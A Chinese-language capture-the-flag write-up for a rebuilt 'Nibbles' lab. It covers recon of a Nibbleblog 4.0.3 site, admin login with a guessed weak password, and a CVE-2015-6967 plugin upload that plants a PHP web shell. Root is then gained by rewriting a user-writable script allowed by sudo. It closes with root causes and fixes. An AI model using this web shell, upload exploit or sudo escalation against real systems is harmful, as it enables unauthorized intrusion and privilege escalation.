# Nibbles — Writeup

## 目标

从公开博客服务开始，发现 Nibbleblog 4.0.3，利用 My Image 插件的认证后任意文件上传取得 `nibbler` 身份的命令执行，再检查用户目录中的维护归档和 sudo 规则，最终以 root 身份执行可写的维护脚本。

本题的两个 Flag 分别位于 `nibbler` 用户目录和 root 目录。以下过程从一个全新靶机实例开始。

## 1. 侦察公开服务

先扫描目标主机的 TCP 服务：

~~~bash
$ nmap -sC -sV -oN nibbles.nmap <TARGET_IP>
~~~

当前容器对外提供 SSH 和 HTTP 服务。先从 HTTP 页面开始检查：

~~~bash
$ curl -i http://<TARGET_IP>/
~~~

首页内容非常简单。查看原始 HTML，可以发现页面中有一条注释：

~~~html
<b>Hello world!</b>
<!-- /nibbleblog/ -->
~~~

这条注释指向了一个应用目录。访问该目录并检查公开文件：

~~~bash
$ curl -fsS http://<TARGET_IP>/nibbleblog/README | head -n 8
====== Nibbleblog ======
Version: v4.0.3
Codename: Coffee
Release date: 2014-04-01
~~~

由此确认目标运行的是 Nibbleblog 4.0.3。它不是一个只展示欢迎信息的静态页面，后续需要检查 CMS 的管理功能和公开数据目录。

当前重建的 CMS 会生成指向 `nibbles.trytopwn.test` 的绝对链接。若使用浏览器访问，发现页面链接跳转到该主机名时，将目标 IP 加入本地 hosts：

~~~bash
$ TARGET_IP='<TARGET_IP>'
$ printf '%s nibbles.trytopwn.test\\n' "$TARGET_IP" | sudo tee -a /etc/hosts
~~~

## 2. 枚举 CMS 用户与站点配置

Nibbleblog 将用户和站点配置保存在 XML 文件中。检查公开可访问的用户资料：

~~~bash
$ curl -fsS http://<TARGET_IP>/nibbleblog/content/private/users.xml | grep -o 'username="[^"]*"'
username="admin"
~~~

这确认了后台账户名为 `admin`。用户资料还包含登录失败计数和黑名单相关记录，因此不应通过大量密码尝试来获取凭据。

继续查看站点配置：

~~~bash
$ curl -fsS http://<TARGET_IP>/nibbleblog/content/private/config.xml | grep -iE 'Nibbles|nibbles'
~~~

当前重建的站点名称为 `Nibbles`，通知邮箱为 `nibbles@nibbles.local`。这些值并不是明文密码，但与机器名称形成了明显的上下文线索。

在原题中，管理员使用了弱口令 `nibbles`。这是基于站点名称和配置线索进行的一次有依据的人工猜测，不是从 XML 文件中直接读取到的凭据，也不应通过暴力破解来获得。

## 3. 登录管理后台

管理入口为 `/nibbleblog/admin.php`。使用已确认的用户名和上下文线索进行登录：

~~~bash
$ curl -i -c cookies.txt -b cookies.txt \
  --data-urlencode 'username=admin' \
  --data-urlencode 'password=nibbles' \
  'http://<TARGET_IP>/nibbleblog/admin.php?controller=user&action=login'
~~~

使用同一会话访问控制面板：

~~~bash
$ curl -i -b cookies.txt \
  'http://<TARGET_IP>/nibbleblog/admin.php?controller=dashboard&action=view'
~~~

成功登录后，可以访问后台的 Plugins 管理页面。检查 `My Image` 插件的配置功能。该插件用于维护博客首页图片，配置表单包含一个名为 `image` 的文件上传字段。

## 4. 利用 My Image 文件上传取得命令执行

Nibbleblog 4.0.3 的 My Image 插件存在 CVE-2015-6967。问题不在于上传控件是否显示为图片字段，而在于服务端如何处理实际收到的文件。

上游 `admin/controllers/plugins/config.bit` 的处理逻辑会根据上传文件名取得扩展名，并把文件保存为：

~~~php
$extension = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
$destination = PATH_PLUGINS_DB.$plugin->get_dir_name();
$complete = $destination.'/'.$field_name.'.'.$extension;

if (move_uploaded_file($file["tmp_name"], $complete))
{
    // ...
}
~~~

这里的 `$field_name` 来自表单字段。My Image 插件的上传字段名是 `image`，因此上传名为 `proof.php` 的文件后，服务端会将它保存为插件目录中的 `image.php`。

服务端没有把上传内容限制为安全的图片格式，也没有阻止 PHP 扩展名。由于该目录位于 Web 可访问的应用目录中，上传后的 PHP 文件可以被 Apache/PHP 执行。

先创建一个仅用于验证身份的 PHP 命令入口：

~~~bash
$ cat > shell.php <<'PHP'
<?php
if (isset($_GET['cmd'])) {
    passthru($_GET['cmd']);
}
PHP
~~~

通过已认证的插件配置处理器上传文件：

~~~bash
$ curl -i -b cookies.txt \
  -F 'plugin=my_image' \
  -F 'image=@shell.php;filename=proof.php;type=application/octet-stream' \
  'http://<TARGET_IP>/nibbleblog/admin.php?controller=plugins&action=config&plugin=my_image'
~~~

这个请求只提交 `plugin` 和 `image` 两个字段，刻意不提交表单中的 `image_resize` 隐藏字段。上游控制器只有在收到该字段时才会调用图片缩放逻辑；这里不需要让 PHP 文件经过图片处理。

访问上传处理器保存的文件，确认命令执行身份：

~~~bash
$ curl --get --data-urlencode 'cmd=id -un; id -u' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
nibbler
1001
~~~

命令以 `nibbler` 用户身份运行。这里的身份来自当前 Docker 镜像的 Apache/PHP 运行账户，而不是 Nibbleblog 后台的 `admin` 账户。

读取 User Flag：

~~~bash
$ curl --get --data-urlencode 'cmd=cat /home/nibbler/user.txt' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
~~~

返回内容就是本题需要提交的 User Flag。

## 5. 检查用户目录与维护归档

取得 `nibbler` 命令执行后，先检查用户目录：

~~~bash
$ curl --get --data-urlencode 'cmd=ls -la /home/nibbler' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
~~~

目录中有一个 `personal.zip`。它包含维护脚本，但在全新实例中，归档中的目录尚未展开。

解压归档并查看脚本：

~~~bash
$ curl --get --data-urlencode \
  'cmd=cd /home/nibbler && unzip -oq personal.zip && ls -l personal/stuff/monitor.sh' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
~~~

脚本位于 `personal/stuff/monitor.sh`，归档由 `nibbler` 所有，解压后的脚本也由该用户拥有。文件所有者具有写权限，因此 `nibbler` 可以修改脚本内容。

## 6. 检查 sudo 规则

查看当前用户允许执行的管理命令：

~~~bash
$ curl --get --data-urlencode 'cmd=sudo -n -l' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
~~~

关键授权项是：

~~~text
(root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh
~~~

sudoers 限制了允许执行的脚本路径，却没有保护脚本本身的完整性。被授权执行的文件仍由低权限用户 `nibbler` 所有并可写。

这意味着问题并不在于 sudo 允许执行任意命令，而在于 sudo 以 root 身份执行了一个普通用户可以修改的脚本。

## 7. 修改维护脚本并取得 Root

将维护脚本替换为需要以 root 身份执行的操作。这里将 root 身份证明和 Root Flag 写入临时文件，以便通过现有命令通道读取：

~~~bash
$ curl --get --data-urlencode \
  "cmd=printf '%s\\n' '#!/bin/sh' '/usr/bin/id > /tmp/nibbles-root-proof' '/bin/cat /root/root.txt > /tmp/nibbles-root-flag' '/bin/chmod 0644 /tmp/nibbles-root-flag' > /home/nibbler/personal/stuff/monitor.sh" \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
~~~

通过原有 sudo 规则执行该脚本：

~~~bash
$ curl --get --data-urlencode \
  'cmd=sudo -n /home/nibbler/personal/stuff/monitor.sh && cat /tmp/nibbles-root-proof && cat /tmp/nibbles-root-flag' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
uid=0(root) gid=0(root) groups=0(root)
~~~

`id` 输出证明脚本中的命令以 UID 0 运行。最后一行输出为本题需要提交的 Root Flag。

## 漏洞根因与修复

### CVE-2015-6967：认证后任意文件上传

Nibbleblog 的 My Image 插件接收上传文件时，根据用户提供的文件名扩展名构造保存路径，并使用 `move_uploaded_file()` 保存文件。服务端没有可靠限制可执行文件扩展名，也没有把上传文件放在不可执行的 Web 根目录之外。

修复措施包括：升级到已修复版本；在服务端使用扩展名白名单并验证文件内容；为上传文件生成服务端文件名；将上传内容存放在 Web 根目录之外；禁止上传目录执行 PHP。

### sudo 可写脚本导致权限提升

sudoers 对脚本路径的限制不能替代文件权限保护。如果普通用户能够修改 root 将要执行的脚本，那么该用户就能控制 root 执行的命令。

修复时应将脚本及其父目录设为 root 所有，并确保低权限用户不能写入；同时限制脚本可执行的功能和参数，避免把任意命令执行能力交给维护账户。

## 重建边界

当前 Lab 保留真实 Nibbleblog 4.0.3、原生 My Image 上传处理器、PHP 执行路径和 sudo 权限边界。当前容器采用 Alpine 3.15 与 PHP 7.4，而原题运行在 Ubuntu 环境；原题未公开的首页和 `personal.zip` 内容属于有依据的行为重建，不应描述为原始私有文件。

## 参考资料

- Nibbleblog 上游源码：`[admin/controllers/plugins/config.bit](https://github.com/dignajar/nibbleblog/blob/6fe138276e82ed604bb35a960327a4ac0b485097/admin/controllers/plugins/config.bit)`。
- CVE-2015-6967：`[NVD 漏洞记录](https://nvd.nist.gov/vuln/detail/CVE-2015-6967)`。
- 0xdf：`[HTB: Nibbles](https://0xdf.gitlab.io/2018/06/30/htb-nibbles.html)`。
- cornfield：`[HTB: Nibbles](https://cornfield.sh/htb-nibbles/)`。
